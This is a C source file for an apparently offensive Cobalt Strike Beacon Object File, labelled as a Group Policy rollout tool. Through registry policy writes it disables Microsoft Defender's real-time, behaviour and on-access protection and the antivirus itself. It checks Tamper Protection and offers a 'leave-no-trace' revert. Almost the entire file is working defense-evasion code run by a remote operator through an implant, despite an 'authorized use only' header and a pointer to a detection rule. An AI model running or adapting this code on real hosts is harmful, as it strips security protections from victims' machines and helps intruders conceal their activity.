/* gporoll.c — Group-Policy / administrative-template rollout BOF.
 *
 * Rolls out machine-policy settings on a Windows host by writing the registry
 * values that back them under HKLM. gpedit.msc and domain Group Policy both do
 * exactly this (registry.pol -> the same HKLM\SOFTWARE\Policies keys), so writing
 * the values *is* the policy rollout — no domain, SYSVOL or gpupdate needed.
 *
 * First shipped policy set: disable Microsoft Defender Antivirus, staged to match
 * the documented manual procedure:
 *
 *   status        read-only: report Tamper Protection + current Defender policy
 *   rtp-off       stage 1: Turn off real-time protection      (reboot, then...)
 *   defender-off  stage 2: Turn off Microsoft Defender Antivirus (reboot)
 *   all           write both stages at once
 *   revert        remove the policy values again (leave-no-trace)
 *
 * Generic (apply ANY registry-backed administrative-template policy):
 *   set <HKLM|HKCU> <subkey> <name> <dword|sz> <data>   write + verify
 *   get <HKLM|HKCU> <subkey> <name>                     read (dword/sz)
 *   del <HKLM|HKCU> <subkey> <name>                     remove value
 *
 * Args (packed by the operator via BeaconData, each token a CS string/int):
 *   <str action> [<str hive> <str subkey> <str name> [<str type> <str data>]]
 *   default action: status. Non-registry GPO CSEs (Security Settings, scripts,
 *   firewall, preferences) are out of scope — not registry-backed.
 *
 * HONEST SCOPE (see README "Rest-gaps"):
 *   - Tamper Protection (Win 1909+) guards Defender's settings. While it is ON,
 *     these policy writes are IGNORED / reverted by the AV service. TP CANNOT be
 *     turned off from userland (no registry/script/GPO path — Windows Security UI
 *     or Intune/MDM only). This BOF READS and reports TP; it cannot disable it.
 *   - DisableAntiSpyware is no longer honoured on Win10 2004+/Win11 CLIENT builds
 *     even via GPO; it still applies on Server SKUs / older builds, or with TP off.
 *   - HKLM\SOFTWARE\Policies writes require admin/SYSTEM; full effect needs reboot.
 *
 * AUTHORIZED USE ONLY. Detection: README.md + detection/sigma/defender_policy_disable_windows.yml
 */
#include "bofdefs.h"

#ifdef _WIN32

#define WD_KEY   "SOFTWARE\\Policies\\Microsoft\\Windows Defender"
#define RTP_KEY  "SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection"
#define FEAT_KEY "SOFTWARE\\Microsoft\\Windows Defender\\Features"

/* Freestanding string compare (no libc). Returns 1 on full equality. */
static int seq(const char *a, const char *b) {
    while (*a && *b) { if (*a != *b) return 0; a++; b++; }
    return *a == *b;
}

/* Freestanding string length (no libc). */
static int slen(const char *s) { int n = 0; while (s && s[n]) n++; return n; }

/* Parse an unsigned DWORD from decimal or 0x-hex. Returns 1 on success. */
static int parse_uint(const char *s, DWORD *out) {
    if (s == 0 || *s == 0) return 0;
    DWORD v = 0;
    if (s[0] == '0' && (s[1] == 'x' || s[1] == 'X')) {
        s += 2;
        if (*s == 0) return 0;
        while (*s) {
            char c = *s++;
            DWORD d;
            if      (c >= '0' && c <= '9') d = (DWORD)(c - '0');
            else if (c >= 'a' && c <= 'f') d = (DWORD)(c - 'a' + 10);
            else if (c >= 'A' && c <= 'F') d = (DWORD)(c - 'A' + 10);
            else return 0;
            v = v * 16 + d;
        }
    } else {
        while (*s) {
            char c = *s++;
            if (c < '0' || c > '9') return 0;
            v = v * 10 + (DWORD)(c - '0');
        }
    }
    *out = v;
    return 1;
}

/* Map a hive token to a predefined root key. Registry-backed policy lives in
 * HKLM (machine) and HKCU (user); other hives are deliberately not accepted. */
static int parse_hive(const char *s, HKEY *out) {
    if (seq(s, "HKLM") || seq(s, "hklm") || seq(s, "HKEY_LOCAL_MACHINE")) { *out = HKEY_LOCAL_MACHINE; return 1; }
    if (seq(s, "HKCU") || seq(s, "hkcu") || seq(s, "HKEY_CURRENT_USER"))  { *out = HKEY_CURRENT_USER;  return 1; }
    return 0;
}

/* Create-or-open subkey under root and set one REG_DWORD value. */
static LONG set_dword(HKEY root, const char *subkey, const char *name, DWORD val) {
    HKEY h;
    DWORD disp = 0;
    LONG rc = ADVAPI32$RegCreateKeyExA(root, subkey, 0, 0,
        REG_OPTION_NON_VOLATILE, KEY_WRITE | KEY_WOW64_64KEY, 0, &h, &disp);
    if (rc != ERROR_SUCCESS) return rc;
    rc = ADVAPI32$RegSetValueExA(h, name, 0, REG_DWORD, (const u8 *)&val, sizeof(val));
    ADVAPI32$RegCloseKey(h);
    return rc;
}

/* Create-or-open subkey under root and set one REG_SZ (string) value. */
static LONG set_string(HKEY root, const char *subkey, const char *name, const char *val) {
    HKEY h;
    DWORD disp = 0;
    LONG rc = ADVAPI32$RegCreateKeyExA(root, subkey, 0, 0,
        REG_OPTION_NON_VOLATILE, KEY_WRITE | KEY_WOW64_64KEY, 0, &h, &disp);
    if (rc != ERROR_SUCCESS) return rc;
    rc = ADVAPI32$RegSetValueExA(h, name, 0, REG_SZ, (const u8 *)val, (DWORD)(slen(val) + 1));
    ADVAPI32$RegCloseKey(h);
    return rc;
}

/* Read one REG_DWORD. Returns 1 if present (and stores it), 0 otherwise. */
static int read_dword(HKEY root, const char *subkey, const char *name, DWORD *out) {
    HKEY h;
    if (ADVAPI32$RegOpenKeyExA(root, subkey, 0,
            KEY_QUERY_VALUE | KEY_WOW64_64KEY, &h) != ERROR_SUCCESS)
        return 0;
    DWORD type = 0, cb = sizeof(DWORD), v = 0;
    LONG rc = ADVAPI32$RegQueryValueExA(h, name, 0, &type, (u8 *)&v, &cb);
    ADVAPI32$RegCloseKey(h);
    if (rc != ERROR_SUCCESS || type != REG_DWORD) return 0;
    *out = v;
    return 1;
}

/* Delete one value (ignore "not found"). */
static void del_value(HKEY root, const char *subkey, const char *name) {
    HKEY h;
    if (ADVAPI32$RegOpenKeyExA(root, subkey, 0,
            KEY_SET_VALUE | KEY_WOW64_64KEY, &h) != ERROR_SUCCESS)
        return;
    ADVAPI32$RegDeleteValueA(h, name);
    ADVAPI32$RegCloseKey(h);
}

static void report_state(void) {
    DWORD v;
    BeaconPrintf(CALLBACK_OUTPUT, "[status] DisableAntiSpyware        = %s",
        read_dword(HKEY_LOCAL_MACHINE, WD_KEY, "DisableAntiSpyware", &v) ? (v ? "1 (set)" : "0") : "(unset)");
    BeaconPrintf(CALLBACK_OUTPUT, "[status] DisableRealtimeMonitoring = %s",
        read_dword(HKEY_LOCAL_MACHINE, RTP_KEY, "DisableRealtimeMonitoring", &v) ? (v ? "1 (set)" : "0") : "(unset)");
}

/* ---- Generic registry-backed policy actions (set / get / del) ------------ *
 * These apply ANY administrative-template policy by writing its backing value,
 * across HKLM (machine) and HKCU (user), DWORD and string types. Non-registry
 * GPO client-side extensions (Security Settings, scripts, firewall, preferences)
 * are out of scope — they are not registry-backed and cannot be written here. */

/* Read + print any REG_DWORD / REG_SZ value under root\subkey. */
static void do_get(HKEY root, const char *subkey, const char *name) {
    HKEY h;
    if (ADVAPI32$RegOpenKeyExA(root, subkey, 0,
            KEY_QUERY_VALUE | KEY_WOW64_64KEY, &h) != ERROR_SUCCESS) {
        BeaconPrintf(CALLBACK_ERROR, "[get] open failed (key absent or access denied): %s", subkey);
        return;
    }
    DWORD type = 0, cb = 0;
    LONG rc = ADVAPI32$RegQueryValueExA(h, name, 0, &type, 0, &cb); /* size/type probe */
    if (rc != ERROR_SUCCESS) {
        ADVAPI32$RegCloseKey(h);
        BeaconPrintf(CALLBACK_ERROR, "[get] value not found: %s", name);
        return;
    }
    if (type == REG_DWORD) {
        DWORD v = 0, n = sizeof(v);
        rc = ADVAPI32$RegQueryValueExA(h, name, 0, &type, (u8 *)&v, &n);
        ADVAPI32$RegCloseKey(h);
        if (rc == ERROR_SUCCESS)
            BeaconPrintf(CALLBACK_OUTPUT, "[get] %s = %lu (REG_DWORD)", name, (unsigned long)v);
        else
            BeaconPrintf(CALLBACK_ERROR, "[get] read failed (rc=%ld)", (long)rc);
        return;
    }
    if (type == REG_SZ || type == REG_EXPAND_SZ) {
        char buf[512];
        DWORD n = sizeof(buf);
        rc = ADVAPI32$RegQueryValueExA(h, name, 0, &type, (u8 *)buf, &n);
        ADVAPI32$RegCloseKey(h);
        if (rc == ERROR_SUCCESS) {
            if (n >= sizeof(buf)) n = sizeof(buf) - 1;
            buf[n] = 0;
            BeaconPrintf(CALLBACK_OUTPUT, "[get] %s = \"%s\" (REG_SZ)", name, buf);
        } else if (rc == ERROR_MORE_DATA) {
            BeaconPrintf(CALLBACK_ERROR, "[get] %s: string > 511 bytes, not decoded", name);
        } else {
            BeaconPrintf(CALLBACK_ERROR, "[get] read failed (rc=%ld)", (long)rc);
        }
        return;
    }
    ADVAPI32$RegCloseKey(h);
    BeaconPrintf(CALLBACK_OUTPUT, "[get] %s: type=%lu (%lu bytes) — not dword/sz, not decoded",
        name, (unsigned long)type, (unsigned long)cb);
}

/* Set a REG_DWORD / REG_SZ value, print the outcome, and verify by re-reading. */
static void do_set(HKEY root, const char *subkey, const char *name, const char *type, const char *data) {
    if (seq(type, "dword") || seq(type, "reg_dword") || seq(type, "DWORD")) {
        DWORD v;
        if (!parse_uint(data, &v)) {
            BeaconPrintf(CALLBACK_ERROR, "[set] bad dword value %s (use decimal or 0x-hex)", data ? data : "(none)");
            return;
        }
        LONG rc = set_dword(root, subkey, name, v);
        if (rc == ERROR_SUCCESS) {
            BeaconPrintf(CALLBACK_OUTPUT, "[set] %s\\%s = %lu (REG_DWORD, written)", subkey, name, (unsigned long)v);
            DWORD chk;
            if (read_dword(root, subkey, name, &chk))
                BeaconPrintf(CALLBACK_OUTPUT, "[verify] reads back %lu", (unsigned long)chk);
        } else if (rc == ERROR_ACCESS_DENIED) {
            BeaconPrintf(CALLBACK_ERROR, "[set] %s: access denied — requires admin/SYSTEM for this hive", name);
        } else {
            BeaconPrintf(CALLBACK_ERROR, "[set] %s: RegCreate/SetValue failed (rc=%ld)", name, (long)rc);
        }
        return;
    }
    if (seq(type, "sz") || seq(type, "string") || seq(type, "reg_sz") || seq(type, "SZ")) {
        const char *v = data ? data : "";
        LONG rc = set_string(root, subkey, name, v);
        if (rc == ERROR_SUCCESS) {
            BeaconPrintf(CALLBACK_OUTPUT, "[set] %s\\%s = \"%s\" (REG_SZ, written)", subkey, name, v);
            do_get(root, subkey, name); /* verify */
        } else if (rc == ERROR_ACCESS_DENIED) {
            BeaconPrintf(CALLBACK_ERROR, "[set] %s: access denied — requires admin/SYSTEM for this hive", name);
        } else {
            BeaconPrintf(CALLBACK_ERROR, "[set] %s: RegCreate/SetValue failed (rc=%ld)", name, (long)rc);
        }
        return;
    }
    BeaconPrintf(CALLBACK_ERROR, "[set] unknown type %s (want dword|sz)", type ? type : "(none)");
}

/* Report Tamper Protection and whether it will veto policy writes. Returns 1 if
 * TP looks ENABLED (writes will be ignored/reverted), 0 if off/unreadable. */
static int report_tamper(void) {
    DWORD tp = 0;
    if (!read_dword(HKEY_LOCAL_MACHINE, FEAT_KEY, "TamperProtection", &tp)) {
        BeaconPrintf(CALLBACK_OUTPUT, "[tamper-protection] state unreadable (key absent or access denied)");
        return 0;
    }
    /* Observed encodings: 5 = enabled, 4 = disabled; some builds use 1/0. */
    int on = (tp != 0 && tp != 4);
    BeaconPrintf(CALLBACK_OUTPUT, "[tamper-protection] value=%lu -> %s",
        (unsigned long)tp, on ? "ENABLED" : "disabled");
    if (on) {
        BeaconPrintf(CALLBACK_OUTPUT, "[tamper-protection] WARNING: policy writes will be ignored/reverted while TP is on");
        BeaconPrintf(CALLBACK_OUTPUT, "[tamper-protection] TP cannot be disabled from userland — Windows Security UI or Intune/MDM only (rest-gap)");
    }
    return on;
}

/* Write one value and print an outcome line keyed to the access result. */
static void apply_dword(const char *subkey, const char *name, DWORD val, const char *label) {
    LONG rc = set_dword(HKEY_LOCAL_MACHINE, subkey, name, val);
    if (rc == ERROR_SUCCESS)
        BeaconPrintf(CALLBACK_OUTPUT, "[apply] %s = %lu  (written)", label, (unsigned long)val);
    else if (rc == ERROR_ACCESS_DENIED)
        BeaconPrintf(CALLBACK_ERROR, "[apply] %s: access denied — requires admin/SYSTEM (HKLM policy hive)", label);
    else
        BeaconPrintf(CALLBACK_ERROR, "[apply] %s: RegCreate/SetValue failed (rc=%ld)", label, (long)rc);
}

void go(char *args, int len) {
    datap parser;
    BeaconDataParse(&parser, args, len);
    int alen = 0;
    char *action = BeaconDataExtract(&parser, &alen);
    if (action == 0 || alen <= 0) action = "status";

    /* Generic registry-backed policy actions — apply ANY administrative-template
     * setting, not just the Defender preset. Args after the action:
     *   set <HKLM|HKCU> <subkey> <name> <dword|sz> <data>
     *   get <HKLM|HKCU> <subkey> <name>
     *   del <HKLM|HKCU> <subkey> <name>
     * These skip the Defender-specific Tamper-Protection report below. */
    if (seq(action, "set") || seq(action, "get") || seq(action, "del")) {
        int n = 0;
        char *hiveTok = BeaconDataExtract(&parser, &n);
        char *subkey  = BeaconDataExtract(&parser, &n);
        char *name    = BeaconDataExtract(&parser, &n);
        HKEY root;
        if (hiveTok == 0 || subkey == 0 || name == 0 || !parse_hive(hiveTok, &root)) {
            BeaconPrintf(CALLBACK_ERROR,
                "usage: gporoll set <HKLM|HKCU> <subkey> <name> <dword|sz> <data>");
            BeaconPrintf(CALLBACK_ERROR,
                "       gporoll get|del <HKLM|HKCU> <subkey> <name>");
            return;
        }
        if (seq(action, "get")) { do_get(root, subkey, name); return; }
        if (seq(action, "del")) {
            del_value(root, subkey, name);
            BeaconPrintf(CALLBACK_OUTPUT, "[del] removed %s\\%s (if present)", subkey, name);
            return;
        }
        /* set */
        char *type = BeaconDataExtract(&parser, &n);
        char *data = BeaconDataExtract(&parser, &n);
        if (type == 0) {
            BeaconPrintf(CALLBACK_ERROR,
                "usage: gporoll set <HKLM|HKCU> <subkey> <name> <dword|sz> <data>");
            return;
        }
        do_set(root, subkey, name, type, data);
        return;
    }

    int tp_on = report_tamper();

    if (seq(action, "status")) {
        report_state();
        return;
    }

    int known = 0;

    if (seq(action, "rtp-off") || seq(action, "all")) {
        known = 1;
        BeaconPrintf(CALLBACK_OUTPUT, "[stage 1] Turn off real-time protection");
        apply_dword(RTP_KEY, "DisableRealtimeMonitoring",   1, "Real-Time Protection\\DisableRealtimeMonitoring");
        apply_dword(RTP_KEY, "DisableBehaviorMonitoring",   1, "Real-Time Protection\\DisableBehaviorMonitoring");
        apply_dword(RTP_KEY, "DisableOnAccessProtection",   1, "Real-Time Protection\\DisableOnAccessProtection");
        apply_dword(RTP_KEY, "DisableScanOnRealtimeEnable", 1, "Real-Time Protection\\DisableScanOnRealtimeEnable");
        BeaconPrintf(CALLBACK_OUTPUT, "[stage 1] reboot required for the setting to take effect");
    }

    if (seq(action, "defender-off") || seq(action, "all")) {
        known = 1;
        BeaconPrintf(CALLBACK_OUTPUT, "[stage 2] Turn off Microsoft Defender Antivirus");
        apply_dword(WD_KEY, "DisableAntiSpyware", 1, "Windows Defender\\DisableAntiSpyware");
        BeaconPrintf(CALLBACK_OUTPUT, "[stage 2] NOTE: DisableAntiSpyware is ignored on Win10 2004+/Win11 client builds; effective on Server/older or with TP off");
        BeaconPrintf(CALLBACK_OUTPUT, "[stage 2] reboot required for the setting to take effect");
    }

    if (seq(action, "revert")) {
        known = 1;
        del_value(HKEY_LOCAL_MACHINE, WD_KEY,  "DisableAntiSpyware");
        del_value(HKEY_LOCAL_MACHINE, RTP_KEY, "DisableRealtimeMonitoring");
        del_value(HKEY_LOCAL_MACHINE, RTP_KEY, "DisableBehaviorMonitoring");
        del_value(HKEY_LOCAL_MACHINE, RTP_KEY, "DisableOnAccessProtection");
        del_value(HKEY_LOCAL_MACHINE, RTP_KEY, "DisableScanOnRealtimeEnable");
        BeaconPrintf(CALLBACK_OUTPUT, "[revert] removed Defender-disable policy values (leave-no-trace)");
        return;
    }

    if (!known) {
        BeaconPrintf(CALLBACK_ERROR, "usage: gporoll <status|rtp-off|defender-off|all|revert|set|get|del>");
        return;
    }

    /* Verify what actually stuck — the honest part: if TP is on, the AV service
     * will have reverted the writes, so re-reading proves whether it worked. */
    report_state();
    if (tp_on)
        BeaconPrintf(CALLBACK_OUTPUT, "[verify] if the values above still read (unset)/0, Tamper Protection reverted them — disable TP out-of-band first");
}

#else
void go(char *args, int len) { (void)args; (void)len; }
#endif
